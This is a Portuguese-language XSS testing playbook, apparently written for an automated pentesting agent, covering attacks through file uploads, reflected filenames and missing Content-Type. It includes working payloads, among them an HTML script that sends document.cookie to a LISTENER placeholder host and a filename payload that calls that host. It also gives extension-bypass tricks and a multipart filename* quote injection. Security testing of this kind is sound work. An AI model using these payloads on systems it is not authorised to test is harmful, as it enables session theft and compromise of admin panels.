---
title: XSS — Uploads, nome de arquivo e sniffing
tags: [xss, upload, svg, filename, sniffing, content-type, appcache, stored, blind]
upstream: hexbrainai.com (HackerOne #1010466 CS Money, #380103 DoD/SharePoint, #84601 Twitter, #681617 Brave, #1212067 GitLab)
---

# XSS — uploads, nome de arquivo e sniffing

> Uploads geram XSS de três formas: (1) o **conteúdo** é servido como HTML/SVG,
> (2) o **nome do arquivo** é refletido sem escape em painéis/admin, (3) o
> servidor não envia `Content-Type` e o navegador faz **sniffing**. Frequentemente
> é Blind XSS (dispara no painel do admin).

## Quando usar

- Existe upload de imagem/avatar/anexo/documento/importação.
- O nome do arquivo aparece em listagens, tickets, chats ou e-mails.
- O arquivo é servido por um domínio próprio (ex.: `*.usercontent.com`).

## 1. Conteúdo: SVG e HTML servidos inline

Se o upload aceita `.svg`/`.html` e serve com `Content-Type` de HTML/imagem:

```html
<!-- evil.svg -->
<svg xmlns="http://www.w3.org/2000/svg" onload="alert(document.domain)"/>
```

```html
<!-- evil.html -->
<script>fetch('//LISTENER/?c='+document.cookie)</script>
```

Fluxo (SharePoint clássico): subir `evilsvgfile.svg` em "Insert > Upload File" e
acessar a URL direta (`/Lists/Photos/evilsvgfile.svg`) → stored XSS.

### Bypass de extensão

- `.svg`, `.svgz`, `.html`, `.htm`, `.xhtml`, `.xml`.
- Dupla extensão `evil.html.jpg` (se valida só a última).
- Magic bytes: começar com `GIF89a` e conter `<svg onload=...>`.
- `Content-Type` forjado no multipart.

## 2. Nome de arquivo refletido (Blind XSS)

Se o painel lista "arquivos enviados" com o nome sem escape:

```
filename: "><img src=1 onerror="fetch('//LISTENER/filename')">
```

No CS Money, o payload ia no parâmetro `filename` do upload do chat de suporte e
disparava quando o atendente abria o chat. Mesmo padrão vale para anexos de
ticket, avatares, importações CSV, nome de pasta/favorito.

> Mecânica de OOB, listener e identificador por campo: ver `xss-blind-oob`.
> Aqui o foco é **onde** o nome de arquivo é renderizado.

## 3. Filename em multipart (GitLab)

Para injetar caracteres proibidos (`"`, `'`) no nome e pular o sanitizador
(workhorse/CarrierWave), use `filename*` (RFC 5987):

```
Content-Disposition: form-data; name="1"; filename*=ASCII-8BIT''bbb%22class%3D%22gfm%22a%3D%27.png
```

O nome resultante contém `"` e `'`, que quebram atributos quando a referência é
renderizada. Detalhes do encadeamento com reference filter em
`xss-renderizadores-texto`.

## 4. Sem `Content-Type` → sniffing → XSS

Se um tipo desconhecido (ex.: `.test`) é servido **sem** `Content-Type`, o
navegador faz MIME sniffing e interpreta como HTML:

```
blobstore_url: 1440354519600.txt  →  1440354519600.test
content: <script>alert(93471)</script>
```

O Twitter servia esse arquivo sem `Content-Type` em `ton.twitter.com` → XSS.
Assine a URL com OAuth para torná-la acessível à vítima.

### Bônus: AppCache cache poisoning

O mesmo upload aceitava um **cache manifest** (HTML5 AppCache) que forçava o
navegador a cachear o arquivo XSS (persistência) e a **controlar todo o domínio**
na visão da vítima.

## 5. Casos especiais

- **Nome de torrent** não sanitizado → XSS em `localhost:<porta>` (Brave).
  Brute-force de porta + iframe tornam o ataque remoto.
- **Nome de documento/projeto** exibido em título → stored XSS.
- **UUID/campo controlável** refletido em JSON inline → ver
  `xss-import-uuid-cache`.

## Checklist

- [ ] Upload de `.svg`, `.html`, `.xml`, dupla extensão, polyglot.
- [ ] Acesso direto à URL do arquivo (sem download forçado).
- [ ] `Content-Type` ausente/errado → sniffing.
- [ ] Nome do arquivo exibido em admin/ticket/chat (Blind XSS).
- [ ] `filename*` para injetar aspas em multipart.
- [ ] Upload em domínio que serve outros conteúdos (cache poisoning).

## Evidência mínima (`record_finding`)

- `evidence`: URL do arquivo servido + `Content-Type` da resposta + o payload
  executável (ou callback OOB).
- `control_evidence`: upload de um arquivo benigno no mesmo fluxo, mostrando o
  `Content-Type`/renderização normais.
- `impact`: contexto onde executa (domínio do app, painel do admin, `localhost`).

## Cobertura (`record_coverage`)

- `upload-conteudo` — SVG/HTML aceitos e servidos inline?
- `filename` — nome refletido sem escape?
- `sniffing` — `Content-Type` ausente?
- `blind` — callback recebido (qual campo)?

## Falsos positivos e kill signals

- Arquivo servido com `Content-Disposition: attachment` ou `nosniff` → não
  executa como HTML.
- SVG servido como `image/svg+xml` em `<img>`: scripts em SVG **não** rodam em
  `<img>` (só em navegação direta/iframe).
- Nome de arquivo exibido **escapado** em todos os painéis.
- Upload só acessível ao próprio usuário (self-XSS) e sem caminho para a vítima.

## Orçamento e parada

- Teste conteúdo e `Content-Type` primeiro (barato); filename/blind depois.
- Um caminho de execução (conteúdo servido inline **ou** filename refletido)
  basta; não repita em todo upload.
- Blind depende do tempo do alvo: injete, registre e volte ao listener no fim
  (`xss-blind-oob`).
